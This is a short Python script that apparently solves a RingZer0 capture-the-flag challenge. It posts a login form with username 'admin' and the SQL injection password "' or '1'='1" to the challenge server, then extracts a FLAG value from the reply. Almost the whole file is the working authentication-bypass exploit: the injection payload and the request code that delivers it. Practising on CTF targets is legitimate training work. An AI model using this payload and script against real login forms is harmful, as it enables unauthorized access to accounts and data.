#!/usr/bin/env python3
import re
import urllib.parse
import urllib.request

URL = "http://challenges.ringzer0ctf.com:10001/"
DATA = {
    "username": "admin",
    "password": "' or '1'='1",
}

body = urllib.parse.urlencode(DATA).encode()
req = urllib.request.Request(
    URL,
    data=body,
    headers={
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "codex-ctf-solver/1.0",
    },
)
with urllib.request.urlopen(req, timeout=15) as resp:
    page = resp.read().decode(resp.headers.get_content_charset() or "utf-8", "replace")

match = re.search(r"FLAG-[0-9]+", page)
if not match:
    raise SystemExit("flag not found")

print(match.group(0))
